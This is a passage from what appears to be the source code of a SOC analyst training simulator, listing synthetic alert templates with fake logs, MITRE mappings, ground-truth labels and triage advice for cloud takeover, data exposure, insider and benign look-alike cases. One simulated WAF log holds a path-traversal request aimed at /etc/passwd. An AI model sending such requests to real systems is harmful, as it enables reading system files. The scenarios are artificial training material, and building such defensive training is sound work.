      mitreId: 'T1078.004', mitreName: 'Valid Accounts: Cloud Accounts', mitreTactic: 'Stealth',
      groundTruth: 'True Positive',
      triageGuide: 'Cloud takeover with admin rights moves fast. Disable the keys, revoke sessions, audit EVERYTHING the session touched (especially role assumptions and data-plane reads), and check whether the monitoring role was used to reach data.',
      why: 'A new-geo login without MFA followed by self-minted keys and privilege escalation is not anomalous-but-benign — it is the standard cloud takeover playbook. Each step (key creation, policy attach) is attacker persistence that survives password resets.',
      actions: ['Disable corp-admin access keys + revoke sessions', 'Delete keys/policies the session created', 'CloudTrail-hunt all API calls by the session', 'Re-enable MFA enforcement on the account', 'Check for data access via assumed roles'],
      enrichment: enrichmentFor('malicious', { srcGeo: geo }),
      }
    },
  },
  {
    key: 'public-storage', type: 'Cloud Exposure', source: 'CSPM', severity: 'High', weight: 3,
    gen: (ctx) => ({
      type: 'Cloud Exposure', source: 'CSPM', severity: 'High',
      title: 'Storage Bucket ACL Changed to Public Read',
      description: 'CSPM detected PutBucketAcl granting public-read on prod-data-lake/crm-exports/ containing 1.2M customer records (names, emails, phone numbers, purchase history). Change made by a deploy pipeline identity. External ListObjects activity observed from unauthenticated principals within the hour.',
      srcIP: '10.0.3.100', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 's3-prod-data-lake', username: 'ci-deploy',
      rawLog: `{"ts":"${logTs(1)}","event":"PutBucketAcl","bucket":"prod-data-lake","prefix":"crm-exports/","grantee":"AllUsers","permission":"READ","by":"ci-deploy (pipeline role)","records":"1.2M PII","external_list_requests":${rr(3, 40)},"stack":"terraform apply v2.14.0"}`,
      mitreId: 'T1530', mitreName: 'Data from Cloud Storage Object', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'Exposure + external enumeration = probable collection. Revoke the ACL FIRST (stop the bleeding), then determine exactly what external principals downloaded, and notify per breach-notification obligations if PII left.',
      why: 'Public ACL on a PII bucket converts a configuration mistake into a reportable data breach the moment external actors enumerate it. The observed ListObjects from unauthenticated principals means exposure was discovered — assume collection until access logs prove otherwise.',
      actions: ['Revert bucket ACL to private IMMEDIATELY', 'Pull access logs: list every external GET since the ACL change', 'Determine the pipeline misconfiguration (IaC diff review)', 'Engage legal/compliance for breach-notification assessment', 'Enable block-public-access at account level'],
      enrichment: enrichmentFor('clean'),
    }),
  },
  {
    key: 'mass-download', type: 'Data Security', source: 'DLP', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const smallCount = rr(3,12)
      const count = rr(25,40)
      return {
      type: 'Data Security', source: 'DLP', severity: 'Medium',
      title: 'Unusual Bulk Download Volume from File Server',
      description: `DLP flagged ${victimUser} on ${victimHost} downloading ${smallCount} GB from \\\\file-server-01\\Finance — ${count}x the user's 30-day baseline. Content mix: payroll exports and M&A drafts (CONFIDENTIAL). Destination: local disk, then a compressed archive upload to an uncategorized cloud host. No HR/role-change signal — investigate before judging.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(2)} dlp host=${victimHost} user=${victimUser} action=download src_share="\\\\file-server-01\\Finance" volume=${smallCount}GB baseline_multiple=${count} content="payroll,MA-drafts" class=CONFIDENTIAL stage2="archive → upload to uncategorized host" hr_signal=none policy=DATA-EXFIL-VOL mode=monitor`,
      mitreId: 'T1213', mitreName: 'Data from Information Repositories', mitreTactic: 'Collection',
      groundTruth: 'True Positive',
      triageGuide: 'Volume alone can be legitimate (year-end processing) — the two-stage pattern (copy → archive → external upload) is what makes this suspicious. Verify the destination reputation and the business justification BEFORE engaging HR.',
      why: 'The second stage — archiving then uploading to an uncategorized external host — has no legitimate business pattern. DLP monitor mode did not block, so the data may already be gone; the investigation window is NOW.',
      actions: ['Reputation-check the upload destination; pull the upload record', 'Verify business justification with the user\u2019s manager (no accusation)', 'Determine exact files in the archive (DLP content inspection)', 'Preserve endpoint evidence before user is contacted', 'If unjustified: engage HR/Legal per insider playbook'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'insider-privilege', type: 'Insider Threat', source: 'UEBA', severity: 'Medium', weight: 3,
    gen: (ctx) => {
      const intIp = int(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Insider Threat', source: 'UEBA', severity: 'Medium',
      title: 'Self-granted privileged group membership outside change process',
      description: `UEBA correlated: ${victimUser} added themselves to "Domain Admins" from a workstation (tiering violation), then accessed 3 finance shares never before touched in their 18-month history. No change ticket, no approval workflow entry, no on-call justification. HR signal check pending via SOC manager.`,
      srcIP: intIp, dstIP: '10.0.1.10', srcPort: eport(), dstPort: 88, protocol: 'Kerberos',
      hostname: 'dc-01', username: victimUser,
      rawLog: `ts=${logTs(1)} event=4728 group="Domain Admins" member="${victimUser}" by="${victimUser}" src=${intIp} tiering=violated | share_access=["\\\\fs01\\Finance\\Payroll","\\\\fs01\\Finance\\MA-2026","\\\\fs01\\Finance\\Board"] first_touch=true(18mo history) change_ticket=NONE approval=NONE`,
      mitreId: 'T1078.002', mitreName: 'Valid Accounts: Domain Accounts', mitreTactic: 'Stealth',
      groundTruth: 'True Positive',
      triageGuide: 'Self-elevation + first-touch access to sensitive shares is either an insider incident or a admin shortcut that violates process. Do NOT confront the user. Coordinate with HR via the SOC manager and preserve evidence first.',
      why: 'Legitimate admin changes go through PAM/change workflow. Self-granted Domain Admin with immediate access to payroll and M&A data matches insider collection behavior — and even if innocent, the evidence must be preserved before the user can clean up.',
      actions: ['Preserve evidence: EDR, AD audit logs, file-share access (chain of custody)', 'Notify SOC manager → HR/Legal coordination (do NOT confront)', 'Remove the group membership AFTER evidence capture', 'Review what was accessed/copied from the 3 shares', 'Check for USB/cloud transfers in the same window'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
]

// ============================================================
// FALSE POSITIVES & BENIGN TRUE POSITIVES (learning curveballs)
// ============================================================
const NOISE_TEMPLATES: AlertTemplate[] = [
  {
    key: 'authorized-scan', type: 'Authorized Scanning', source: 'IDS/IPS', severity: 'Low', weight: 8,
    gen: () => {
      const count = rr(20,100)
      const ticketNo = rr(1000,9999)
      return {
      type: 'Authorized Scanning', source: 'IDS/IPS', severity: 'Low',
      title: pickBag('authorized-scan', [
      'Vulnerability scanner traffic from security team',
      'Nessus scan from the allowlisted vulnerability-management subnet',
      'Scheduled vulnerability scan matched an IDS signature',
      'Approved scanner probing internal hosts',
      'Security-team scan job running on the network (allowlisted)',
    ]),
      description: `IDS pattern-matched a Nessus scan from 10.0.3.100 (vulnerability-management subnet) against internal hosts. ${count} ports probed. The scanner IP is on the approved-scanner allowlist and matches scheduled job VULN-${ticketNo}.`,
      srcIP: '10.0.3.100', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: pick([22, 80, 443, 3389, 445]), protocol: 'TCP',
      hostname: 'internal-scan', username: 'scanner_svc',
      rawLog: `${logTs(2)} [**] ET SCAN Nessus Activity [**] 10.0.3.100 -> ${pick(INTERNAL_IPS)} ports=${count} scanner_allowlisted=true job="VULN-${ticketNo}" window="scheduled"`,
      mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
      groundTruth: 'Benign True Positive',
      triageGuide: 'The IDS fired on real scan traffic — now establish WHY it is scanning. Verify: is the source on the approved-scanner allowlist, does the job ID match a scheduled scanning window, who owns the source subnet? Only then decide the disposition and document the authorization reference.',
      why: 'The detection itself is accurate — real scan traffic — but the source is the approved vulnerability scanner with a matching scheduled job. Benign-true-positive is the correct taxonomy; the tool worked as designed.',
      actions: ['Verify scanner IP is allowlisted', 'Confirm job ID against the scanning schedule', 'Close as verified authorized scanning with the ticket referenced', 'Document the signature→scanner correlation for new analysts'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'batch-logins', type: 'SIEM Noise', source: 'SIEM', severity: 'Medium', weight: 7,
    gen: () => {
      const eventCount = rr(500,2200)
      return {
      type: 'SIEM Noise', source: 'SIEM', severity: 'Medium',
      title: pickBag('batch-logins', [
      'Anomalous authentication volume from service account',
      'LDAP bind spike from the batch-processing server',
      'High service-account auth volume during the ETL window',
      'Batch job tripping the auth-volume threshold',
      'svc_batch LDAP bind surge past threshold',
    ]),
      description: `Rule AUTH-VOL-07 fired: ${eventCount} LDAP binds by svc_batch from ${pick(INTERNAL_IPS)} in 5 minutes (threshold 400). The source is the batch-processing server, the timing matches the nightly ETL window, and all binds SUCCEEDED.`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 389, protocol: 'TCP',
      hostname: 'batch-server-01', username: 'svc_batch',
      rawLog: `${logTs(3)} rule=AUTH-VOL-07 src=${pick(INTERNAL_IPS)} dst_port=389 user=svc_batch count=${eventCount} window=5m success_rate=100% correlated_schedule="nightly_etl_02:30" asset_role=batch_server`,
      mitreId: 'T1110.003', mitreName: 'Brute Force: Password Spraying', mitreTactic: 'Credential Access',
      groundTruth: 'False Positive',
      triageGuide: 'All attempts SUCCEEDED is the anomaly to explain — attack tooling is overwhelmingly failures. Correlate the volume against the batch schedule, identify the owning team, and decide what this means for the alert before you disposition it.',
      why: 'A 100% success rate means valid credentials doing expected work: the nightly ETL. The rule cannot distinguish volume-from-attack vs volume-from-automation — this is the classic rule-tuning false positive that wastes analyst time.',
      actions: ['Confirm correlation with the ETL schedule', 'Tune rule AUTH-VOL-07: exclude svc_batch or require failures', 'Close as legitimate batch activity with the schedule on record', 'Add the tuning decision to the knowledge base'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'pentest', type: 'Authorized Test', source: 'WAF', severity: 'High', weight: 5,
    gen: () => {
      const pickVal = pick(['prod-web-01', 'app-server-03'])
      const ticketNo = rr(1000,9999)
      return {
      type: 'Authorized Test', source: 'WAF', severity: 'High',
      title: 'Exploit attempts from internal pentest range',
      description: `WAF blocked ${rr(20, 90)} exploit attempts (SQLi, path traversal, deserialization gadgets) against ${pickVal} from 172.16.0.55. Source belongs to the internal red-team range; change CHG-${ticketNo} "Quarterly pentest" is active and covers this window.`,
      srcIP: '172.16.0.55', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: pickVal, username: 'red-team',
      rawLog: `ts=${logTs(2)} waf=BLOCK src=172.16.0.55 req="GET /api/export?id=../../etc/passwd" rule=930100 | change=CHG-${ticketNo} "Quarterly pentest" window=active team=red authorized_range=172.16.0.0/24`,
      mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
      groundTruth: 'Benign True Positive',
      triageGuide: 'The payloads are genuine exploit attempts — the question is WHO sent them. Verify the source range against CMDB ownership, check the change-management system for an active authorized-testing record covering this window and scope. Any mismatch (wrong target, expired window, unknown range) changes everything.',
      why: 'The detections are genuine attack traffic (true detection), but the source range, active change record and current window confirm an authorized penetration test. Document the ticket reference, scope and window on record, then handle the alert as authorized testing activity.',
      actions: ['Verify change ticket + window + scope', 'Note findings for the pentest report', 'Close as authorized testing activity referencing the ticket', 'Flag scope mismatches to the SOC lead'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'backup-exfil-lookalike', type: 'SIEM Noise', source: 'DLP', severity: 'Medium', weight: 5,
    gen: () => {
      const hitCount = rr(50,300)
      const smallCount = rr(5,15)
      const hitCount2 = rr(100,999)
      return {
      type: 'SIEM Noise', source: 'DLP', severity: 'Medium',
      title: 'Nightly bulk transfer flagged by exfiltration heuristic',
      description: `DLP heuristic EXFIL-03 flagged ${hitCount} GB flowing from db-server-02 to 10.0.9.20 (offsite vault) — volume is ${smallCount}x the DLP per-host baseline. Destination is the sanctioned backup vault; job BACKUP-${hitCount2} completed with status OK at 03:12.`,
      srcIP: '10.0.2.10', dstIP: '10.0.9.20', srcPort: eport(), dstPort: 10000, protocol: 'TCP',
      hostname: 'db-server-02', username: 'svc_backup',
      rawLog: `{"ts":"${logTs(120)}","rule":"EXFIL-03","src":"db-server-02","dst":"10.0.9.20:10000","bytes":"${hitCount}GB","baseline_multiple":${smallCount},"dest_class":"internal_backup_vault","job":"BACKUP-${hitCount2}","job_status":"OK","completed":"03:12"}`,
      mitreId: 'T1048', mitreName: 'Exfiltration Over Alternative Protocol', mitreTactic: 'Exfiltration',
      groundTruth: 'False Positive',
      triageGuide: 'Volume alone is a weak exfil indicator — destination class is stronger. Establish where this traffic actually goes (internal vs external), whether a scheduled job matches the timing, and whether the job record shows success before you decide.',
      why: 'The rule fired on volume alone, ignoring that the destination is the sanctioned internal backup vault and a matching job succeeded. Volume-based heuristics need destination-awareness — this is a rule-logic false positive.',
      actions: ['Verify job record + vault destination class', 'Tune EXFIL-03 to weight destination (internal vs external)', 'Close as sanctioned backup traffic with the job record referenced', 'Add vault subnets to rule context'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'marketing-blast', type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low', weight: 5,
    gen: () => {
      const eventCount = rr(800,4000)
      const smallCount = rr(3,12)
      return {
      type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low',
      title: 'Bulk email with links flagged by phish heuristics',
      description: `Heuristic PHISH-URL-09 flagged a campaign of ${eventCount} emails from marketing@corp containing ${smallCount} links + an attachment. Sender is SPF/DKIM-aligned internal marketing, list is the opted-in newsletter segment, and the "suspicious" link is the corporate UTM-shortened domain.`,
      srcIP: '10.0.1.5', dstIP: 'internal', srcPort: 25, dstPort: null, protocol: 'SMTP',
      hostname: 'mail-gateway', username: 'marketing',
      rawLog: `ts=${logTs(4)} from="marketing@corp.example" volume=${eventCount} spf=pass dkim=pass dmarc=pass links=${smallCount} attachment="newsletter-q${rr(1, 4)}.pdf" trigger="link_count+attachment" list="opted_in_newsletter" utm_domain="go.corp.example"`,
      mitreId: 'T1566.002', mitreName: 'Phishing: Spearphishing Link', mitreTactic: 'Initial Access',
      groundTruth: 'False Positive',
      triageGuide: 'Many links + attachment is the trigger — now authenticate the sender. Check SPF/DKIM/DMARC alignment, whether recipients are on an opted-in distribution list, and whether the link domains are corporate-owned shorteners. Decide only after the sender identity is established.',
      why: 'Legitimate bulk marketing mail with proper authentication and an owned short-link domain superficially resembles phishing (many links + attachment). The heuristic lacks reputation context for the corporate shortener — a tuning gap, not an attack.',
      actions: ['Confirm SPF/DKIM/DMARC alignment', 'Allow-list the corporate UTM domain in the heuristic', 'Close as legitimate corporate mail with the alignment evidence', 'Document for marketing-campaign pre-notification process'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  // ---- v13 benign-lookalike expansion (FP / BTP practice set) ----
  {
    key: 'software-update-powershell', type: 'Script Blocked', source: 'EDR', severity: 'Medium', weight: 5,
    gen: () => {
      // v67(a): one host + one patch-day drawn ONCE and shared across
      // prose, hostname and rawLog — no independent re-picks per field.
      const host = pick(WORKSTATIONS)
      const day = pick(['Tuesday', 'Wednesday', 'Thursday'])
      return {
      type: 'Script Blocked', source: 'EDR', severity: 'Medium',
      title: 'Encoded PowerShell execution from management agent',
      description: `EDR flagged an encoded PowerShell command on ${host} launched by the RMM management service. The script decodes to a software-update installation routine and the activity falls inside the ${day} patch window; publisher is the internal software-distribution service account.`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: host, username: 'svc_rmm',
      rawLog: `{"ts":"${logTs(5)}","event":"4688","host":"${host}","parent":"rmm-agent.exe","proc":"powershell.exe","cmd":"-enc ${hex(48)}","decoded":"Install-SoftwareUpdate -Package '2026-${rr(1, 12)}-cumulative' -Source 'dist.corp.example'","publisher":"svc_rmm","change_window":"patch-${day.toLowerCase()}","signature":"dist.corp.example verified"}`,
      mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Encoded PowerShell always deserves scrutiny — now identify the ACTOR behind it. Which parent process launched it, what does the decoded payload do, who signed the package, and does the timing match an approved change window?',
      why: 'The behavior pattern (encoded PowerShell from a user-writable context) is exactly what malware abuses — but here the parent is the RMM agent, the decoded payload is a signed update routine, and the timing matches the approved patch window. Authorized administration: benign true positive.',
      actions: ['Verify the parent process is the RMM agent', 'Decode the command and match it to the change record', 'Confirm the package signature and distribution source', 'Add the RMM script pattern to the EDR allowlist to stop repeat alerts'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'new-hire-anomaly', type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium', weight: 4,
    gen: () => {
      const pickVal = pick(['npatel', 'rwong', 'kchen'])
      const tinyCount = rr(2,6)
      return {
      type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium',
      title: 'First-time sign-in pattern for new account',
      description: `UEBA flagged a ${tinyCount}-day-old account signing in from a new device and ${pick(['a new city', 'a new ISP', 'a new device class'])} within its first week. No baseline exists yet — the model scores the deviation high because everything is "first time".`,
      srcIP: ext(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'login.microsoftonline.com', username: pickVal,
      rawLog: `{"ts":"${logTs(9)}","event":"signin","upn":"${pickVal}@corp.example","account_age_days":${tinyCount},"mfa":"satisfied (FIDO2)","device":"compliant, Intune-enrolled","risk":"first_use_baseline_absent","location":"${pick(['Austin, US', 'Manchester, UK', 'Pune, IN'])}","result":"success"}`,
      mitreId: 'T1078.004', mitreName: 'Valid Accounts: Cloud Accounts', mitreTactic: 'Stealth',
      groundTruth: 'False Positive',
      triageGuide: 'New accounts break every baseline by definition. Check: account age, MFA method and result, device compliance state, and whether HR/joiner records match the start date. Decide with that context.',
      why: 'The anomaly is an artifact of a missing baseline, not of compromise: brand-new account, satisfied phishing-resistant MFA, compliant enrolled device, and a start date matching HR records. A UEBA cold-start false positive.',
      actions: ['Verify account start date against HR joiner records', 'Confirm MFA method and device compliance', 'Close as expected cold-start behavior with the joiner record cited', 'Consider a 14-day new-hire UEBA grace window'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'vpn-geo-change', type: 'Impossible Travel', source: 'IAM', severity: 'High', weight: 4,
    gen: () => {
      const count = rr(9,40)
      // v67(a): one user + one geo pair drawn ONCE, shared across prose,
      // username and rawLog — the corroboration facts must agree.
      const user = pick(USERNAMES)
      const prev = pick(['Frankfurt, DE', 'Amsterdam, NL', 'Dublin, IE'])
      const curr = pick(['Chicago, US', 'Austin, US', 'Toronto, CA'])
      return {
      type: 'Impossible Travel', source: 'IAM', severity: 'High',
      title: 'Sign-in from new country for remote-work user',
      description: `Impossible-travel detection fired for ${user}: previous sign-in ${prev}, current sign-in ${curr}, gap ${count} hours. MFA was satisfied each time and the new geo matches an active travel request.`,
      srcIP: ext(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'vpn-gateway', username: user,
      rawLog: `{"ts":"${logTs(15)}","event":"signin","user":"${user}","prev_geo":"${prev}","curr_geo":"${curr}","delta_h":${count},"mfa":"push approved","device":"known device hash","travel_request":"TRV-${rr(1000, 9999)} active","risk_engine":"impossible_travel"}`,
      mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Stealth',
      groundTruth: 'False Positive',
      triageGuide: 'Impossible travel is a high-value signal — but geography can be legitimate. Corroborate: MFA result, device familiarity, and whether an approved travel request covers the location change. A real takeover usually shows DENIED MFA or unknown devices.',
      why: 'The geo jump is real but explained: known device hash, satisfied MFA, and an active travel request matching the destination. With phishing-resistant MFA and device binding, a stolen-credential takeover is unlikely — travel-context false positive.',
      actions: ['Corroborate the travel request with the user or manager', 'Verify device hash and MFA results', 'Close as approved travel with the corroboration documented', 'Feed travel windows into the risk engine to cut repeat noise'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'admin-psexec-legit', type: 'Remote Execution', source: 'EDR', severity: 'Medium', weight: 4,
    gen: () => {
      const pickVal = pick(['bastion-host', 'monitoring-01'])
      const ticketNo = rr(1000,9999)
      return {
      type: 'Remote Execution', source: 'EDR', severity: 'Medium',
      title: 'PsExec-style remote service creation between servers',
      description: `EDR flagged remote service creation (PAExec/PsExec pattern) from ${pickVal} to ${pick(HOSTNAMES)}: an admin-account context deployed a patch service binary. Activity timestamp falls inside change record CHG-${ticketNo} "quarterly server patching".`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 445, protocol: 'SMB',
      hostname: pick(HOSTNAMES), username: 'patch_admin',
      rawLog: `{"ts":"${logTs(7)}","event":"7045","host":"${pick(HOSTNAMES)}","service":"PAExec-${ticketNo}","image":"\\\\${pickVal}\\\\admin$\\\\paexec.exe","account":"corp\\\\patch_admin","parent":"services.exe","change":"CHG-${ticketNo} quarterly patching","window":"approved 01:00-04:00"}`,
      mitreId: 'T1021.002', mitreName: 'Remote Services: SMB/Windows Admin Shares', mitreTactic: 'Lateral Movement',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Remote service creation is the classic attacker lateral-movement move AND the classic admin patching tool. Discriminate: source host (jump server or random workstation?), account (patch admin or user?), timing (change window or not?), and the binary path.',
      why: 'Every artifact fits authorized administration: the source is the patching jump host, the account is the dedicated patch service, the timing and target match an approved change record. Real lateral movement rarely walks this cleanly — benign true positive with documentation.',
      actions: ['Verify source host is the patching jump server', 'Match the change record and window', 'Confirm the account is the dedicated patch service', 'Document as authorized patching with the CHG reference'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'saas-oauth-approved', type: 'OAuth Grant', source: 'IAM', severity: 'Low', weight: 3,
    gen: () => {
      const count = rr(3,40)
      const ticketNo = rr(1000,9999)
      return {
      type: 'OAuth Grant', source: 'IAM', severity: 'Low',
      title: 'New third-party OAuth grant with broad mailbox scope',
      description: `Identity protection flagged a new OAuth consent: ${pick(['DocuSign', 'Adobe Acrobat Sign', 'Zoom Scheduler'])} granted Mail.ReadWrite + Files.Read by ${count} users. The app publisher is verified and the grant follows a procurement-approved rollout (ticket SD-${ticketNo}).`,
      srcIP: int(), dstIP: int(), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'login.microsoftonline.com', username: `${count} users`,
      rawLog: `{"ts":"${logTs(11)}","event":"consent","app":"${pick(['DocuSign', 'Adobe Acrobat Sign'])}","publisher":"verified","scopes":["Mail.ReadWrite","Files.Read"],"grants":${count},"procurement":"SD-${ticketNo} approved","tenant_restriction":"n/a","risk":"new_grant_pattern"}`,
      mitreId: 'T1098.001', mitreName: 'Account Manipulation: Additional Cloud Roles', mitreTactic: 'Persistence',
      groundTruth: 'False Positive',
      triageGuide: 'Illicit OAuth grants are a real persistence vector — the question is whether THIS grant is sanctioned. Check: publisher verification, the procurement/approval ticket, scope necessity, and whether rollout matches the planned user set.',
      why: 'The grant pattern matches the flagged persistence technique, but the publisher is verified, scopes match the product function, and the rollout follows an approved procurement ticket. Sanctioned SaaS rollout — false positive, with the app added to the approved list.',
      actions: ['Verify the procurement/approval ticket', 'Confirm publisher verification and scope necessity', 'Close as sanctioned rollout with the ticket referenced', 'Add the app to the approved OAuth allowlist'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'devtools-api-testing', type: 'API Abuse', source: 'WAF', severity: 'Low', weight: 3,
    gen: () => {
      const hitCount = rr(200,900)
      return {
      type: 'API Abuse', source: 'WAF', severity: 'Low',
      title: 'Enumeration-pattern requests from internal range',
      description: `API gateway flagged ${hitCount} rapid sequential requests (401/403 responses) against /api/v2/orders from ${pick(INTERNAL_IPS)} with a curl user-agent. The source subnet is the engineering range and the pattern matches sprint release testing.`,
      srcIP: '172.16.0.10', dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'api-gateway-01', username: 'svc_cicd',
      rawLog: `ts=${logTs(6)} apigw src=172.16.0.10 ua="curl/8.5.0" path="/api/v2/orders?id=${rr(1, 99)}" rate=${hitCount}/10m resp="401/403" auth="staging key" owner="eng-release" sprint="rel-${rr(1, 30)}" window="deploy qa"`,
      mitreId: 'T1595.002', mitreName: 'Active Scanning: Vulnerability Scanning', mitreTactic: 'Reconnaissance',
      groundTruth: 'False Positive',
      triageGuide: 'Enumeration patterns from INSIDE the network change the question: who owns the source, is the traffic authenticated, and does the timing match release activity? External scanners and internal developers look identical until you check ownership.',
      why: 'The source is the engineering release subnet, the auth material is a staging key, and the pattern matches the deploy/QA window of the current release sprint. Developer testing that tripped the enumeration heuristic — false positive, worth an allowlist rule for the staging key.',
      actions: ['Confirm source subnet ownership with engineering', 'Match the request window to the release calendar', 'Close as developer QA testing with the release record cited', 'Allowlist the staging key with a rate cap for future sprints'],
      enrichment: enrichmentFor('scanner'),
      }
    },
  },
  // ---- v59 company-realistic noise expansion (queue-model upgrade) ----
  // The engine's generation model now produces a company-like queue:
  // noise-dominated singles, burst families, near-duplicate refires and
  // a business-day rhythm (see shared/intensity.ts). These templates are
  // the new flavors real corporate queues produce all day long.
  {
    key: 'vpn-mfa-flaky', type: 'SIEM Noise', source: 'VPN Gateway', severity: 'Medium', weight: 8,
    gen: () => {
      const smallCount = rr(4,9)
      const tinyCount = rr(2,5)
      return {
      type: 'SIEM Noise', source: 'VPN Gateway', severity: 'Medium',
      title: pickBag('vpn-mfa-flaky', [
      'Repeated VPN MFA push fatigue pattern',
      'MFA pushes auto-approved from a pocket after travel',
      'Cluster of MFA prompts approved while commuting',
      'VPN MFA prompt storm (device matches registered profile)',
      'Fatigue-like MFA pattern from a returning traveler',
    ]),
      description: `Rule VPN-MFA-FATIGUE-01 fired: ${smallCount} MFA pushes to ${pick(USERNAMES)} within 4 minutes, ${tinyCount} approved. The user is connecting from a new city after a red-eye and the phone is auto-approving from a pocket. Identity provider shows the same device ID and FIDO key as the registered profile.`,
      srcIP: pick(EXTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: `vpn-gw-${pick(['01', '02'])}`, username: pick(USERNAMES),
      rawLog: `ts=${logTs(6)} rule=VPN-MFA-FATIGUE-01 user=${pick(USERNAMES)} pushes=${smallCount} window=4m approved=${tinyCount} device_id=${hex(8)} registered_device=true auth_method=fido2 new_geo=true travel_history="prior week: office"`,
      mitreId: 'T1621', mitreName: 'Multi-Factor Authentication Request Generation', mitreTactic: 'Credential Access',
      groundTruth: 'False Positive',
      triageGuide: 'Fatigue-pattern rules cannot see the phone in the pocket. Establish identity continuity: is the device ID the registered one, did the user connect from this city before, does the travel make sense against calendar or HR data? MFA fatigue as an attack shows DENIED pushes and a final success after pressure — compare approval ratios before deciding.',
      why: 'The same registered device and FIDO key approved the pushes from a plausible new location. The rule counts pushes but never weighs device continuity — travel-day MFA patterns are its classic blind spot.',
      actions: ['Verify device ID against the registered profile', 'Check prior-connection history for the new geo', 'Confirm approval ratio (attack fatigue shows denials first)', 'Close as user-driven MFA retries on travel day'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'usb-charge-mount', type: 'SIEM Noise', source: 'DLP', severity: 'Low', weight: 7,
    gen: () => {
      const smallCount = rr(2,30)
      return {
      type: 'SIEM Noise', source: 'DLP', severity: 'Low',
      title: pickBag('usb-charge-mount', [
      'USB mass-storage mount on workstation',
      'Unencrypted USB drive mounted on a corporate workstation',
      'Personal USB stick used on a managed endpoint',
      'DLP flags USB storage mount (photos inbound, no corporate data)',
      'USB device-control policy hit on a workstation',
    ]),
      description: `DLP device-control policy flagged a USB mass-storage mount on ${pick(WORKSTATIONS)} by ${pick(USERNAMES)} — policy requires encryption. Volume label "SANDISK_${hex(4).toUpperCase()}" mounted, ${smallCount} photos copied to the local Pictures folder; direction is device-to-host (inbound), no corporate data touched.`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: null, dstPort: null, protocol: 'USB',
      hostname: pick(WORKSTATIONS), username: pick(USERNAMES),
      rawLog: `${logTs(2)} dlp host=${pick(WORKSTATIONS)} user=${pick(USERNAMES)} event=usb_mount vid=0781 pid=5583 volume="SANDISK_${hex(4).toUpperCase()}" serial=${hex(10).toUpperCase()} files_read=${smallCount} files_written=0 direction=device_to_host policy=usb_encrypted_only`,
      mitreId: 'T1091', mitreName: 'Replication Through Removable Media', mitreTactic: 'Lateral Movement',
      groundTruth: 'Benign True Positive',
      triageGuide: 'The mount is real — the question is data direction. Read the DLP counters: files_read vs files_written. A corporate-data exfil shows host-to-device writes; personal photos inbound show the inverse. Then check the user against the policy exception list.',
      why: 'A genuine device-control detection, but the traffic direction is inbound personal files with zero corporate writes. The policy fires on ANY unencrypted mount regardless of direction — correct detection, benign activity.',
      actions: ['Verify files_written counter is zero', 'Check the serial against prior mounts for this user', 'Remind the user of the encryption policy', 'Close as inbound personal media, no data egress'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'onboarding-lockout', type: 'SIEM Noise', source: 'IAM', severity: 'Medium', weight: 6,
    gen: () => {
      const smallCount = rr(5,12)
      const ticketNo = rr(10000,99999)
      return {
      type: 'SIEM Noise', source: 'IAM', severity: 'Medium',
      title: 'Account lockout from onboarding-day typo pattern',
      description: `Rule IAM-LOCKOUT-03: ${pick(USERNAMES)} locked after ${smallCount} failed logons in 10 minutes from ${pick(INTERNAL_IPS)}. Account was provisioned this morning (start date today); failures are wrong-password on day one, helpdesk ticket SD-${ticketNo} already open for "new laptop password setup".`,
      srcIP: pick(INTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: eport(), dstPort: 389, protocol: 'TCP',
